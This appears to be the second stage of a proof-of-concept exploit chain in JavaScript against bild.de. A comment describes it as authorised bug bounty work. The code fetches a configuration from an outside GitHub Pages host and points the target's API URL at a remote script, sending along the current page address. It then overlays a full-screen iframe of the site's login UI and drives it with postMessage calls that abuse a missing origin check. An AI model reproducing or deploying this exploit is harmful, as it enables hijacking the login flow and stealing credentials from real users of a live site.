/* Stage 2 of an authorised bug bounty PoC.
   Runs on the spiele.bild.de origin, reached through the locoUrl issue (AXELSPRINGERSE-BY83UGMC).
   It then exercises the missing origin check on kr3m-cas2.bild.de/ui/ui.html. */
(function () {
  var TOP = location.href;
  fetch("https://nguyenkhai98.github.io/tvassets/p/asnmt-chain/cfg.json")
    .then(function (r) { return r.json(); })
    .then(function (cfg) {
      cfg.connectorConfigs[0].settings.apiUrl =
        "https://nguyenkhai98.github.io/tvassets/p/asnmt-g16/cas.js?top=" + encodeURIComponent(TOP);
      var f = document.createElement("iframe");
      f.src = "https://kr3m-cas2.bild.de/ui/ui.html";
      f.setAttribute("style", "width:1000px;height:560px;position:fixed;top:30px;left:30px;z-index:2147483647;border:0");
      document.body.appendChild(f);
      f.onload = function () {
        f.contentWindow.postMessage(
          { name: "cas2UiPing", payload: { clientConfig: cfg, appUrl: "https://spiele.bild.de/" }, callbackId: "z;1" }, "*");
        setTimeout(function () {
          f.contentWindow.postMessage(
            { name: "showLoginOverlay",
              payload: { tags: [], initialValues: {}, internal: { isLoggedIn: false }, customButtons: [] },
              callbackId: "z;2" }, "*");
        }, 3000);
      };
    });
})();
